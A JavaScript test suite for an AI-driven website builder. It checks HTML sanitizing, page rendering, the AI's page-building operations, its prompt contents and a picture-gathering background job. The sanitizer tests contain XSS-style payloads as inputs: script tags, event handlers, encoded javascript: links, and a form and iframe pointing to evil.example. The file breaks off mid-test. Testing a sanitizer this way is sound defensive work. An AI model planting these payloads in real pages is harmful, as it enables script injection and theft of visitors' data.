// 🔴 PAGES THE AI BUILDS FROM SCRATCH (Bryson, 2026-12-29: "the webiste builder ai ... honestly sucks. its not doing what i want
// and its missing or not using/seeing the examples of what i want for websites and booking pages plus the info i uploaded such
// as the add ons", then "its using the templates we normally have for clients unless they pay for custom built and its not
// changing them or making anything custom"). The AI now writes each page's own HTML. What it writes is cleaned so it can never
// break a rule (no scripts, no links back to BoldLine or relative links, only their own photos, no emojis or dashes), the
// working parts (booking with every package and add-on, the contact form, every review, every town) are drawn by the site
// itself from tokens, and anything a page must show is added if the AI left it out. It sees his example pictures, gets every
// fact the OS holds, and runs on the newest Opus. Driven in a browser at 390, 768, 1280 and 1600. KB site-custom-build.
import { readFileSync } from "node:fs";
import { createRequire } from "node:module";
let pass = 0, fail = 0;
const ok = (name, cond, info) => { if (cond) pass++; else { fail++; console.log("  ✗ " + name + (info !== undefined ? "  " + JSON.stringify(info).slice(0, 400) : "")); } };
const src = (f) => readFileSync(new URL(f, import.meta.url), "utf8");
const X = await import("../netlify/lib/site-custom.mjs");
const D = await import("../netlify/lib/site-design.mjs");
const R = await import("../netlify/lib/site-render.mjs");
const A = await import("../netlify/lib/site-ai.mjs");
const BG = await import("../netlify/functions/site-ai-background.mjs");
const UI = src("../index.html"), BGS = src("../netlify/functions/site-ai-background.mjs") + src("../netlify/lib/site-job.mjs");   // the request prep moved to site-job (2027-01-02), shared with site-claude

// ── A business with everything filled in ─────────────────────────────────────────────────────────────────────
const U = "https://abc.supabase.co/storage/v1/object/public/client-media/cv/";
const P = [0, 1, 2, 3, 4].map((i) => `${U}p${i}.jpg`);
const VID = `${U}walk.mp4`;
const TOWNS = ["Gilbert", "Chandler", "Mesa", "Tempe", "Queen Creek", "San Tan Valley", "Scottsdale"];
const REVIEWS = [["Ana R.", "Car looks brand new, amazing work on the leather."], ["Bo T.", "Fast, careful and on time. Booking was easy."], ["Cy M.", "They got dog hair out I thought was permanent."],
  ["Di L.", "Ceramic coat still beads water a year later."], ["Ed K.", "Fair price and they explained everything."], ["Flo S.", "Best detail in the valley, hands down."], ["Gus P.", "Booked online in a minute."]];
const base = (extra = {}) => ({ id: "cv", name: "Covet Detailing", niche: "Auto Detailing", landingSlug: "covet", businessPhone: "(602) 555-0100", businessAddress: "123 Main St, Gilbert, AZ 85234",
  campaignSetup: { serviceArea: TOWNS.join(", ") }, intake: { how: "book" }, contactWays: "both",
  mediaLibrary: [...P.map((url, i) => ({ path: `cv/p${i}.jpg`, url, category: "photo", label: `job ${i}`, subject: i === 3 ? "team" : "results" })), { path: "cv/walk.mp4", url: VID, category: "video", label: "walkaround" }],
  booking: { on: true, packages: [{ id: "p1", name: "Full Detail", price: "$250", minutes: 240, desc: "Inside and out, hand washed.", group: "Detailing" }, { id: "p2", name: "Interior Reset", price: "$160", minutes: 150, group: "Detailing" },
    { id: "p3", name: "Ceramic Coating", price: "$900", minutes: 480, desc: "Years of gloss.", group: "Protection" }],
    addons: [{ id: "a1", name: "Engine Bay Clean", price: "$60", minutes: 30 }, { id: "a2", name: "Pet Hair Removal", price: "$40", minutes: 30, only: ["p1", "p2"] }, { id: "a3", name: "Headlight Restore", price: "$80", minutes: 45 }] },
  siteLikes: [{ id: "l1", url: "https://www.example-studio.com", note: "Dark, big photos, bold type", shots: ["cv/likes/a1.png", "cv/likes/a2.png"], frames: ["cv/likes/f1.jpg", "cv/likes/f2.jpg", "cv/likes/f3.jpg", "cv/likes/f4.jpg", "cv/likes/f5.jpg", "cv/likes/f6.jpg"], use: true },
    { id: "l2", url: "https://another.example", note: "The way prices are laid out", shots: ["cv/likes/b1.png"], use: true }, { id: "l3", url: "https://off.example", shots: ["cv/likes/off.png"], use: false }],
  bookingLikes: [{ id: "b1", note: "Big package cards like this", read: "Three steps, large cards, a calendar strip", files: [{ path: "cv/booking/k1.png", type: "image/png" }, { path: "cv/booking/k2.mp4", type: "video/mp4" }] }],
  websiteIntake: { different: "We started in a garage in Gilbert and still hand wash every car.", services: "Full details from $250, ceramic from $900" },
  website: { theme: "showcase", publicEmail: "hi@covet.example", hours: "Mon to Sat, 7am to 6pm", reviews: REVIEWS.map(([name, text]) => ({ name, text, stars: 5 })),
    content: { hero: { eyebrow: "Mobile detailing", headline: "Love your car again", sub: "Hand washed, deep cleaned and protected at your door." }, cta: { headline: "Ready when you are", sub: "Pick a time that suits you." },
      about: { headline: "Built on clean cars", story: ["We started in a garage.", "Now we cover the whole East Valley."] },
      services: [{ name: "Full Detail", blurb: "Inside and out", detail: "Every panel, seat and vent." }, { name: "Interior Reset", blurb: "Like new inside", detail: "Steam, extract and condition." },
        { name: "Ceramic Coating", blurb: "Gloss that lasts", detail: "Prep, polish and a coating rated for years." }, { name: "Paint Correction", blurb: "Swirls gone", detail: "Machine polished in stages." }] } }, ...extra });

// What a good answer from the AI looks like: its own sections, with the working parts placed as tokens.
const CSS = `body[data-custom] .hd .nav a{letter-spacing:.02em}
.x-hero{display:grid;gap:28px;padding:120px 0 64px;align-items:center}.x-hero h1{font-size:clamp(40px,8vw,96px);line-height:.95}
.x-hero figure{margin:0}.x-hero img{width:100%;aspect-ratio:4/3;object-fit:cover;border-radius:var(--r)}
@media(min-width:900px){.x-hero{grid-template-columns:1.1fr .9fr}}
.x-band{padding:64px 0;background:linear-gradient(180deg,transparent,color-mix(in srgb,var(--ac) 10%,transparent),transparent)}
.x-split{display:grid;gap:24px}@media(min-width:900px){.x-split{grid-template-columns:1fr 1fr}}
@media (prefers-reduced-motion: reduce){*{animation:none!important;transition:none!important}}`;
const PAGES = {
  home: `<section class="x-hero wrap"><div><p class="eyebrow">{{eyebrow}}</p><h1 class="disp">{{headline}}</h1><p>{{subline}}</p><p>{{cta}} {{cta_call}}</p>{{rating}}</div>
<figure><img src="${P[0]}" alt="A black truck after a full detail"></figure></section>
<section class="x-band"><div class="wrap"><h2 class="disp rv">What we do</h2>{{services_brief}}<p><a class="ghost" href="{{link:services}}">See every service</a> <a href="#work">See our work</a></p></div></section>
<section id="work"><div class="wrap"><h2>Recent work</h2>{{gallery}}</div></section>
<section class="x-band"><div class="wrap"><h2>What customers say</h2>{{reviews}}</div></section>
<section><div class="wrap"><h2>We come to you in {{area}}</h2></div></section>
<section class="x-band"><div class="wrap"><h2 class="disp">{{cta_headline}}</h2><p>{{cta_sub}}</p>{{cta}}</div></section>`,
  services: `<section class="x-hero wrap"><div><h1 class="disp">Services and prices</h1><p>Everything we do, and what it costs.</p></div><figure><img src="${P[1]}" alt="Interior"></figure></section>
<section><div class="wrap">{{services}}</div></section><section class="x-band"><div class="wrap"><h2>Packages</h2>{{packages}}{{addons}}<p><a class="btn" href="{{book_link}}">Book a time</a></p></div></section>`,
  about: `<section class="x-hero wrap"><div><h1 class="disp">{{about_headline}}</h1></div><figure><img src="${P[3]}" alt="The crew"></figure></section>
<section><div class="wrap x-split">{{story}}<video src="${VID}" controls playsinline></video></div></section><section class="x-band"><div class="wrap">{{why}}{{steps}}{{faq}}</div></section>`,
  reviews: `<section class="x-hero wrap"><div><h1 class="disp">Reviews</h1>{{rating}}</div></section><section><div class="wrap">{{reviews}}{{review_links}}</div></section>`,
  contact: `<section class="x-hero wrap"><div><h1 class="disp">Talk to us</h1><p>We answer fast.</p></div></section><section><div class="wrap x-split">{{contact_form}}<div>{{contact_info}}{{hours}}{{map}}</div></div></section>`,
  book: `<section class="x-hero wrap"><div><h1 class="disp">Book your detail</h1><p>Pick a package, then a time.</p></div></section><section><div class="wrap">{{booking}}</div></section>`,
};
const design = () => ({ ...D.cleanDesign({ name: "Night Garage", base: "editorial", colors: { bg: "#0E1412", surface: "#151C19", ink: "#F3EBDD", muted: "#B9B2A6", accent: "#C9A86A" }, headingFont: "Cormorant Garamond", bodyFont: "Manrope", radius: 10, css: CSS },
  { photos: P.map((url) => ({ url })) }), pages: Object.fromEntries(Object.entries(PAGES).map(([k, v]) => [k, X.cleanCustomHtml(v, { okPhotos: P, okMedia: [VID] })])) });
const built = (extra) => { const c = base(extra); return { ...c, website: { ...c.website, design: design() } }; };
const BASE = "https://covet.example";
const mainOf = (h) => h.slice(h.indexOf("<main"), h.indexOf("</main>"));
const clean = (h, o = { okPhotos: P, okMedia: [VID] }) => X.cleanCustomHtml(h, o);

// ── 1. The cleaner: whatever the AI writes, it can never break a rule ─────────────────────────────────────────
{
  const bad = clean(`<section onclick="steal()" style="position:fixed"><script>alert(1)</script><style>body{display:none}</style><iframe src="https://evil.example"></iframe>
<form action="https://evil.example"><input type="text" name="card"><button>Pay</button></form><p>ok</p>
<a href="javascript:alert(1)">x</a><a href="jav&#x61;script:alert(1)">y</a><a href="/about">rel</a><a href="about">rel2</a><a href="//evil.example">pr</a><a href="http://plain.example">http</a>
<a href="https://boldline.media/">us</a><a href="https://user:pw@evil.example">cred</a><img src="https://evil.example/x.png"><img src="data:image/png;base64,AAAA"><img src="${P[0]}" onerror="x()">
<svg viewBox="0 0 10 10"><foreignObject><p>x</p></foreignObject><animate attributeName="href" to="javascript:alert(1)"/><use href="https://evil.example/s.svg#a"/><path d="M0 0L10 10"/></svg>
<div id="sf" class="hd ft x">reserved</div><div data-x="1" class="mine">data</div></section>`);
  ok("🔴 no scripts, styles, frames or forms of its own (the site's own form and booking are the only ones)", !/<script|<style|<iframe|<form|<button|<input/i.test(bad));
  ok("🔴 no event handlers or inline styles", !/\son[a-z]+=|style=/i.test(bad));
  ok("🔴 no scripts in links, however they are dressed up", !/javascript|&#x61;/i.test(bad));
  ok("🔴 no relative links (they once sent a preview's button to the OS) and no plain http", !/href="(?!https:)/.test(bad.replace(/href="\{\{/g, 'href="https:')) && !/plain\.example|\/about"|"about"/.test(bad));
  ok("🔴 never a link back to BoldLine, never a link with a password in it", !/boldline/i.test(bad) && !/user:pw/.test(bad));
  ok("🔴 only their own photos: an outside picture or an inline one is removed", !/evil\.example\/x\.png|data:image/.test(bad) && bad.includes(`src="${P[0]}"`));
  ok("🔴 drawings can't run anything or pull anything in", !/foreignObject|<animate|evil\.example\/s\.svg/i.test(bad) && /<path d="M0 0L10 10"/.test(bad));
  ok("🔴 the ids and classes our own scripts use can't be borrowed (a fake form or header)", !/id="sf"/.test(bad) && !/class="[^"]*\b(hd|ft)\b/.test(bad) && /class="x"/.test(bad));
  ok("data attributes go (our scripts read some of them)", !/data-x/.test(bad) && /class="mine"/.test(bad));
  const words = clean(`<h2>Five stars ★★★★★ ✓ 😀🔥 fast — and – careful - always</h2><p>Built by BoldLine Media. {{headline}} {{nope}} {{ booking }}</p>`);
  ok("🔴 the writing rules on every word: no dashes, no emojis, ★ and ✓ stay, never our name", !/[—–]/.test(words) && !/😀|🔥/.test(words) && /★★★★★ ✓/.test(words) && /fast, and, careful, always/.test(words) && !/boldline/i.test(words));
  ok("tokens it may use stay; made-up ones are removed", /\{\{headline\}\}/.test(words) && /\{\{booking\}\}/.test(words) && !/nope/.test(words));
  const links = clean(`<a href="{{link:services}}">s</a><a href="{{link:x-gift-cards}}">g</a><a href="#work">w</a><a href="{{book_link}}">b</a><a href="tel:(602) 555-0100">t</a><a href="mailto:hi@covet.example">m</a><a href="https://maps.google.com/?q=x">map</a>`);
  ok("the links it may use: a page of the site, a section, booking, phone, email, a real address", /\{\{link:services\}\}/.test(links) && /\{\{link:x-gift-cards\}\}/.test(links) && /\{\{anchor:work\}\}/.test(links)
    && /\{\{book_link\}\}/.test(links) && /href="tel:6025550100"/.test(links) && /mailto:hi@covet\.example/.test(links) && /https:\/\/maps\.google\.com/.test(links));
  ok("a page has a size limit", clean(`<p>${"word ".repeat(40000)}</p>`).length <= X.MAX_PAGE_HTML);
  // 🔴 Every page is cleaned again each time it is drawn, so cleaning must give the same page twice (an anchor once vanished
  // on its second cleaning).
  const twice = Object.entries(PAGES).filter(([, v]) => clean(clean(v)) !== clean(v)).map(([k]) => k);
  ok("🔴 cleaning a page twice gives the same page (it is cleaned again every time it is drawn)", twice.length === 0 && clean(clean(links)) === clean(links), twice);
  ok("a tick box or a choice may be drawn; a text box may not", /type="checkbox"/.test(clean(`<label><input type="checkbox"> Yes</label>`)) && !/<input/.test(clean(`<input name="x">`)));
}

// ── 2. The pages drawn ──────────────────────────────────────────────────────────────────────────────────────
const site = built();
const HTML = Object.fromEntries(["home", "services", "about", "reviews", "contact", "book"].map((pg) => [pg, R.renderSite(site, pg, { base: BASE })]));
{
  const H = HTML.home, m = mainOf(H);
  ok("🔴 the home page is the AI's own, not a template's", /class="x-hero wrap"/.test(m) && !/class="hero/.test(m) && /data-own="1"/.test(H) && /data-custom="1"/.test(H));
  ok("the header and footer stay ours around it (menu, phone, booking button), in the custom look", /<header class="hd/.test(H) && /class="ft/.test(H) && /--bg:#0E1412/.test(H) && /Cormorant\+Garamond/.test(H));
  ok("its stylesheet is on the page, then the guard", H.indexOf(".x-hero{display:grid") > 0 && H.indexOf(D.DESIGN_GUARD) > H.indexOf(".x-hero{display:grid"));
  ok("the word tokens show his words from the Words tab", m.includes("Love your car again") && m.includes("Mobile detailing") && m.includes("Hand washed, deep cleaned") && m.includes("Ready when you are"));
  ok("🔴 every service is on the home page", ["Full Detail", "Interior Reset", "Ceramic Coating", "Paint Correction"].every((n) => m.includes(n)));
  ok("🔴 every review he has is shown", REVIEWS.every(([, t]) => HTML.reviews.includes(t.slice(0, 20))));
  ok("🔴 every service area, every time (a line naming towns names all of them)", TOWNS.every((t) => m.includes(t)));
  ok("its own photos are served smaller from storage, never changed (KB os-photo-weight)", /\/storage\/v1\/render\/image\/public\/client-media\/cv\/p0\.jpg/.test(m) && !m.includes(`src="${P[0]}"`));
  ok("a link to a section goes to that section on this page, written out in full", /href="https:\/\/covet\.example\/#work"/.test(m));
  ok("a link to a page of the site goes there and is marked for the preview", /href="https:\/\/covet\.example\/services\/" data-page="services"/.test(m));
  const S = mainOf(HTML.services);
  ok("🔴 every package, with its price, and every add-on (Bryson: \"the info i uploaded such as the add ons\")", ["Full Detail", "$250", "Interior Reset", "Ceramic Coating", "$900"].every((x) => S.includes(x))
    && ["Engine Bay Clean", "$60", "Pet Hair Removal", "Headlight Restore", "$80"].every((x) => S.includes(x)));
  ok("each service with its full detail on the Services page", S.includes("Every panel, seat and vent.") && S.includes("Machine polished in stages."));
  ok("the book button goes to the Book page", /href="https:\/\/covet\.example\/book\/"/.test(S));
  const B = HTML.book, Bm = mainOf(B);
  ok("🔴 the booking widget is on the Book page, working, with every package and add-on", /id="bk"/.test(Bm) && /id="bkp"/.test(Bm) && /id="bka"/.test(Bm) && /Engine Bay Clean/.test(Bm) && /Ceramic Coating/.test(Bm) && /bkform/.test(Bm) && /BK=/.test(B) || /bkdays/.test(Bm));
  const C = mainOf(HTML.contact);
  ok("🔴 the contact page has the form and every way to get in touch", /id="sf"/.test(C) && /tel:/.test(C) && /mailto:hi@covet\.example/.test(C) && /Mon to Sat, 7am to 6pm/.test(C) && /class="map x-map/.test(C));
  ok("the about page has the story, the video and the people", /We started in a garage/.test(mainOf(HTML.about)) && mainOf(HTML.about).includes(VID));
  const all = Object.values(HTML).join("\n");
  ok("🔴 no relative links anywhere on any page", !/<a\b[^>]*\shref="(?!https:|tel:|mailto:|sms:)/i.test(all));
  ok("🔴 no BoldLine, no emojis, no dashes in what a visitor reads", !/boldline/i.test(Object.values(HTML).map(mainOf).join("")) && !/\p{Extended_Pictographic}/u.test(Object.values(HTML).map((h) => mainOf(h).replace(/[★✓]/g, "")).join(""))
    && !/[—–]/.test(Object.values(HTML).map((h) => mainOf(h).replace(/<[^>]+>/g, "")).join("")));
  ok("the site check finds nothing missing", R.siteMissing(site, {}).length === 0, R.siteMissing(site, {}));
  // A detector that can't fail proves nothing: the same check on a page with a relative link must catch it.
  ok("(the relative link check catches one when there is one)", /<a\b[^>]*\shref="(?!https:|tel:|mailto:|sms:)/i.test(`${all}<a href="/about">x</a>`));
}
{
  // Anything a page must show, the site adds if the AI left it out.
  const thin = built(); thin.website.design.pages = { services: clean("<section><h1>Our work</h1><p>Hand finished, every time.</p></section>"), book: clean("<section><h1>Book</h1><p>Pick a time that suits you.</p></section>"),
    contact: clean("<section><h1>Contact</h1><p>Say hello any time.</p></section>"), reviews: clean("<section><h1>Reviews</h1><p>Loved by drivers.</p></section>") };
  const s = mainOf(R.renderSite(thin, "services", { base: BASE })), b = mainOf(R.renderSite(thin, "book", { base: BASE })), c = mainOf(R.renderSite(thin, "contact", { base: BASE })), r = mainOf(R.renderSite(thin, "reviews", { base: BASE }));
  ok("🔴 left out by the AI, still there: every service, the booking widget, the contact form, every review", ["Full Detail", "Paint Correction"].every((n) => s.includes(n)) && /id="bkp"/.test(b) && /id="sf"/.test(c) && REVIEWS.every(([, t]) => r.includes(t.slice(0, 20))));
  const callOnly = built({ contactWays: "phone", intake: { how: "call" } });
  const co = mainOf(R.renderSite(callOnly, "contact", { base: BASE }));
  ok("🔴 call only: no form, even when the AI placed one (a big call button instead)", !/id="sf"/.test(co) && /tel:/.test(co));
  const noBook = built({ intake: { how: "quote" } });
  ok("booking off: the booking token is a button to get in touch, not a dead widget", !/id="bkp"/.test(mainOf(R.renderSite(noBook, "home", { base: BASE }))));
  const off = built(); off.website.photoOff = [P[0]];
  ok("🔴 a photo he switched off never shows, on a page the AI built either", !mainOf(R.renderSite(off, "home", { base: BASE })).includes("cv/p0.jpg"));
  const sneaky = built(); sneaky.website.design.pages = { home: `<section><h1>Hi</h1><script>alert(1)</script><a href="/x">x</a><img src="https://evil.example/a.png"></section>` };
  const sh = mainOf(R.renderSite(sneaky, "home", { base: BASE }));
  ok("🔴 a page saved before cleaning is cleaned again as it is drawn", !/<script>alert|href="\/x"|evil\.example/.test(sh) && /<h1>Hi<\/h1>/.test(sh));
  const tpl = built(); tpl.website.design.on = false;
  ok("switched to a template, the template draws every page again (the built pages are kept for later)", /class="hero/.test(mainOf(R.renderSite({ ...tpl, website: { ...tpl.website, theme: "showcase" } }, "home", { base: BASE })))
    && !!tpl.website.design.pages.home);
  ok("an unbuilt page is the base design's page in the custom look", /data-custom="1"/.test(R.renderSite(built(), "x-none", { base: BASE })) || /--bg:#0E1412/.test(R.renderSite({ ...site, website: { ...site.website, design: { ...site.website.design, pages: { home: site.website.design.pages.home } } } }, "about", { base: BASE })));
  const sc = built(); sc.website.design = { ...sc.website.design, base: "showcase" };
  const scH = R.renderSite(sc, "home", { base: BASE });
  ok("🔴 the template's white-on-photo header never lands on a page the AI built", /body\[data-page="home"\]:not\(\[data-own\]\) \.hd:not\(\.solid\)\{color:#fff\}/.test(scH) && !/body\[data-page="home"\] \.hd:not\(\.solid\)/.test(scH)
    && /data-own="1"/.test(scH) && /body\[data-theme=cinematic\]:not\(\[data-own\]\) \.hd:not\(\.solid\) \.brand/.test(R.renderSite({ ...sc, website: { ...sc.website, design: { ...sc.website.design, base: "cinematic" } } }, "home", { base: BASE })));
  const extra = built(); extra.website.extraPages = [{ slug: "gift-cards", title: "Gift Cards", content: { headline: "Gift cards", intro: "Give a clean car.", sections: [{ heading: "How it works", text: "Pick an amount." }, { heading: "Use it", text: "Any service." }] } }];
  extra.website.design.pages["x-gift-cards"] = clean(`<section class="x-hero wrap"><h1>Give a clean car</h1><p>Gift cards for any service we offer.</p></section>`);
  ok("an extra page can be built from scratch too", /Give a clean car/.test(mainOf(R.renderSite(extra, "x-gift-cards", { base: BASE }))));
}

// ── 3. Applying the AI's answer ──────────────────────────────────────────────────────────────────────────────
{
  const cl = base(), photos = P.map((url) => ({ url, own: true }));
  const look = { name: "Night Garage", base: "editorial", colors: { bg: "#0E1412", ink: "#F3EBDD", accent: "#C9A86A" }, css: ".x{color:red}" };
  const r = A.applySiteOps({ content: {}, extraPages: [] }, [{ op: "set_page", target: "home", html: PAGES.home }, { op: "set_design", design: look }, { op: "set_page", target: "services", html: PAGES.services }], { layout: [{ key: "hero" }], photos, videos: [VID], cl });
  ok("🔴 one answer designs the look and builds pages, in any order it wrote them", r.draft.design && r.draft.design.on === true && !!r.draft.design.pages.home && !!r.draft.design.pages.services
    && r.done[0] === "Designed a custom look: Night Garage" && r.done.includes("Built the Home page from scratch"), r.done);
  ok("what it built is cleaned as it is stored", !/<script/.test(A.applySiteOps(r.draft, [{ op: "set_page", target: "about", html: "<section><h1>About us</h1><p>We love clean cars here.</p><script>x</script></section>" }], { photos, cl }).draft.design.pages.about));
  ok("a later look change keeps the pages", !!A.applySiteOps(r.draft, [{ op: "set_design", design: { css: ".y{}" } }], { photos, cl }).draft.design.pages.home);
  const again = A.applySiteOps(r.draft, [{ op: "set_page", target: "home", html: PAGES.home }, { op: "clear_page", target: "services" }], { photos, cl });
  ok("rebuilding and giving a page back are said in plain words", again.done.includes("Rebuilt the Home page") && again.done.includes("Gave the Services page back to the base design") && !again.draft.design.pages.services);
  const no = A.applySiteOps({ content: {} }, [{ op: "set_page", target: "home", html: PAGES.home }, { op: "set_page", target: "pricing", html: PAGES.home }, { op: "set_page", target: "x-nope", html: PAGES.home }], { photos, cl });
  ok("no look yet, a page that doesn't exist: skipped and said so", !no.draft.design && no.skipped.length === 3, no.skipped);
  const offBook = A.applySiteOps(r.draft, [{ op: "set_page", target: "book", html: PAGES.book }], { photos, cl: base({ intake: { how: "quote" } }) });
  ok("no Book page while online booking is off", offBook.skipped.length === 1 && /Booking card/.test(offBook.skipped[0]));
  const big = A.applySiteOps(r.draft, ["about", "reviews", "contact", "book", "x-a"].map((t) => ({ op: "set_page", target: t, html: `<section><h1>x</h1><p>${"Clean cars all day long. ".repeat(2400)}</p></section>` })), { photos, cl });
  ok("all the pages together have a size limit", Object.values(big.draft.design.pages).reduce((n, x) => n + x.length, 0) <= A.MAX_ALL_PAGES);
  ok("set_page and clear_page are on its menu, with the page html", ["set_page", "clear_page"].every((x) => A.SITE_AI_TOOL.input_schema.properties.changes.items.properties.op.enum.includes(x)) && !!A.SITE_AI_TOOL.input_schema.properties.changes.items.properties.html);
}

// ── 4. What it is told ────────────────────────────────────────────────────────────────────────────────────────
{
  const cl = base();
  const sys = A.siteAISystem(cl, { photos: P.map((url, i) => ({ url, own: true, subject: i === 3 ? "team" : "results" })), pictures: { likes: 3, booking: 1, photos: 5 } });
  ok("🔴 it gets every package with prices, every add-on (and which package each goes with)", /Full Detail, \$250, about 4 hours/.test(sys) && /Engine Bay Clean, \$60/.test(sys) && /Pet Hair Removal, \$40, adds about 30 minutes \(only with Full Detail, Interior Reset\)/.test(sys));
  ok("🔴 it gets every town, the reviews, how customers book, the hours, the videos and the checklist answers", TOWNS.every((t) => sys.includes(t)) && /Ana R\.|Car looks brand new/.test(sys) && /book online on the Book page/.test(sys)
    && /Mon to Sat, 7am to 6pm/.test(sys) && sys.includes(VID) && /started in a garage in Gilbert/.test(sys));
  ok("🔴 it is told what the booking pages he likes show, and that pictures of them came with his message", /Big package cards like this/.test(sys) && /Pictures of booking pages he likes/.test(sys) && /Screenshots of websites he likes/.test(sys));
  ok("🔴 it is told to build every page from scratch, not to add colours to a template, and never told it can't", /you write each page's own HTML from scratch/.test(sys) && /not one of our templates with new colours/.test(sys) && !/cannot change/i.test(sys));
  ok("it knows every token and what each draws", Object.keys(X.CUSTOM_TOKENS).every((t) => sys.includes(`{{${t}}}`)) && sys.includes(X.TOKEN_MARKUP));
  ok("🔴 the page rules: phone first at four widths, no sideways scroll, any count, logo never boxed, no hard edges, reduced motion", /390 pixels wide/.test(sys) && /768, 1280 and 1600/.test(sys) && /nothing may ever scroll sideways/.test(sys)
    && /1 item or 12/.test(sys) && /never a box, border or background behind it/.test(sys) && /No hard edges/.test(sys) && /prefers-reduced-motion: reduce/.test(sys));
  ok("🔴 the writing rules: no dashes, no emojis, no made-up facts, no BoldLine, no staff names", /NEVER use a dash/.test(sys) && /No emojis/.test(sys) && /Never invent facts/.test(sys) && /Never mention BoldLine/.test(sys) && /Never name a person who works at the business/.test(sys));
  ok("no dashes in what it is told (a model mirrors its prompt)", !/[—–]/.test(sys));
  ok("its own photos are listed with what each shows", sys.includes(`${P[3]} own team`));
  const st = A.siteAIState({ draft: { content: cl.website.content, design: design(), extraPages: [{ slug: "gift-cards", title: "Gift Cards", content: {} }] }, layout: [{ key: "hero" }], bookOn: true, structure: "<header class=\"hd\">", pageStructure: "<main>", bookStructure: "<div class=\"bk\">" });
  ok("it sees which pages it built and which are left, with the HTML of each it built", /Pages on the site: home, services, about, reviews, contact, book, x-gift-cards\./.test(st) && /Built by you: home, services, about, reviews, contact, book\./.test(st)
    && /Still drawn by the base design: x-gift-cards/.test(st) && st.includes("The home page you built:"));
  ok("it sees the header, an unbuilt page and the booking widget it styles", /<header class="hd">/.test(st) && /How the base design draws a page/.test(st) && /The booking widget inside \{\{booking\}\}/.test(st));
}

// ── 5. The background job ─────────────────────────────────────────────────────────────────────────────────────
{
  ok("🔴 the newest Opus, the one before it if that is turned down", A.SITE_AI_MODEL === "claude-opus-5-6" && A.SITE_AI_FALLBACK_MODEL === "claude-opus-5-5");
  ok("🔴 it thinks harder and has room for whole pages, streamed (a big answer takes minutes)", /effort: "high" }, cache_control: \{ type: "ephemeral" \}/.test(BGS) && /thinking: \{ type: "adaptive" \}/.test(BGS) && /const MAX_OUT = 32000/.test(BGS) && /\.finalMessage\(\)/.test(BGS) && /messages\.stream\(/.test(BGS));
  ok("🔴 the parts that never change between messages are cached for an hour (rules, facts, pictures)", /const CACHE = \{ type: "ephemeral", ttl: "1h" \}/.test(BGS) && /cache_control: CACHE \}\]/.test(BGS) && /blocks\[blocks\.length - 1\] = \{ \.\.\.blocks\[blocks\.length - 1\], cache_control: CACHE \}/.test(BGS));
  ok("🔴 the draft as it is right now goes with his latest message, after everything cached", /last\.content = \[\{ type: "text", text: siteAIState\(/.test(BGS) && /messages\[0\]\.content = \[\.\.\.pics\.blocks, \.\.\.messages\[0\]\.content\]/.test(BGS));
  ok("🔴 cut off before it finished: nothing is changed, and he's told to ask for less", /stop_reason === "max_tokens"/.test(BGS) && /draft: null \}\);\s*return json/.test(BGS));
  ok("🔴 it stops itself before Netlify does, and says so (the OS never sees this function's own reply)", /DEADLINE_MS = 14 \* 60 \* 1000/.test(BGS) && /AbortSignal\.timeout\(/.test(BGS) && /That took too long to build/.test(BGS) && /const fail = async/.test(BGS) && /return \{ error: "Say what you'd like changed\." \}/.test(BGS) && /if \(job\.error\) return fail\(job\.error\)/.test(BGS));
  ok("🔴 a big site fits: the OS sends it packed, the job unpacks it with a size limit", /gunzipSync\(Buffer\.from\(body\.gz, "base64"\), \{ maxOutputLength: 8e6 \}\)/.test(BGS) && /new CompressionStream\("gzip"\)/.test(UI));
  ok("it remembers what it changed, and is never sent an error as if it had said it", /Changes I made: \$\{m\.done\.join/.test(UI) && /next\.filter\(m=>!m\.error&&!m\.note\)\.map\(siteAiTurn\)/.test(UI) && /MAX_TURNS = 16/.test(BGS));
  ok("🔴 it never writes the website: its one write is its answer, on its own server-owned key", (BGS.match(/\.update\(/g) || []).length === 1 && /siteAiJob: job/.test(BGS));

  // The pictures, with stand-ins for storage and the web.
  const real = globalThis.fetch, asked = [];
  const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]), JPG = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 0, 0, 0]);
  globalThis.fetch = async (u) => { asked.push(String(u)); const s = String(u);
    if (s.includes("f3.jpg")) return new Response("<html>not a picture</html>", { status: 200, headers: { "content-type": "image/jpeg" } });
    if (s.includes("p4.jpg")) return new Response("nope", { status: 404 });
    return new Response(s.includes(".jpg") ? JPG : PNG, { status: 200, headers: { "content-type": "image/png" } }); };
  const signed = [];
  const db = { storage: { from: (bucket) => ({ createSignedUrl: async (path, secs, opt) => { signed.push({ bucket, path, opt }); return { data: { signedUrl: `https://abc.supabase.co/storage/v1/render/image/sign/${bucket}/${path}?token=t${signed.length}` } }; } }) } };
  const cl = base();
  const got = await BG.gatherPictures(db, cl, P.map((url) => ({ url, own: true, subject: "results" })));
  globalThis.fetch = real;
  const texts = got.blocks.filter((b) => b.type === "text").map((b) => b.text).join("\n"), imgs = got.blocks.filter((b) => b.type === "image");
  ok("🔴 it sees the screenshots and video frames of the sites he likes, labelled by site", /example-studio\.com\), picture 1 of/.test(texts) && /another\.example\), picture 1 of 1/.test(texts) && /What he likes about it: Dark, big photos, bold type/.test(texts));
  ok("a site he switched off is left out; a long video gives a few frames spread through it", !signed.some((x) => /off\.png/.test(x.path)) && signed.filter((x) => /likes\/f\d/.test(x.path)).length === 4 && signed.some((x) => /f6\.jpg/.test(x.path)));
  ok("🔴 it sees the booking pages he likes (pictures, not the videos)", /Booking page he likes, example 1, picture 1 of 1\. What he wants from it: Big package cards like this/.test(texts) && !signed.some((x) => /k2\.mp4/.test(x.path)));
  ok("🔴 private files are read through a smaller copy from storage, never the file itself, and links never reach the AI", signed.every((x) => x.bucket === "owner-files" && x.opt && x.opt.transform && x.opt.transform.width === 1568 && x.opt.transform.resize === "contain")
    && imgs.every((b) => b.source.type === "base64"));
  ok("its own photos come as small copies, with the address it uses on a page", asked.some((u) => /render\/image\/public\/client-media\/cv\/p0\.jpg\?width=400/.test(u)) && texts.includes(`Photo ${P[0]} (results)`));
  ok("🔴 a broken picture or one that isn't a picture is skipped, never sent (it would fail the whole message)", got.likes === 6 && got.photos === 4 && imgs.length === 6 + 1 + 4 && imgs.every((b) => ["image/png", "image/jpeg"].includes(b.source.media_type)));
  ok("the type comes from the file itself, not its label", imgs.some((b) => b.source.media_type === "image/jpeg"));
  ok("the cache breakpoint sits on the last picture", got.blocks[got.blocks.length - 1].cache_control && got.blocks.filter((b) => b.cache_control).length === 1);

  // Stepping down when a request is turned down, and never on anything else. (Its notes in the function log are muted here.)
  const quiet = console.error; console.error = () => {};
  const tries = [];
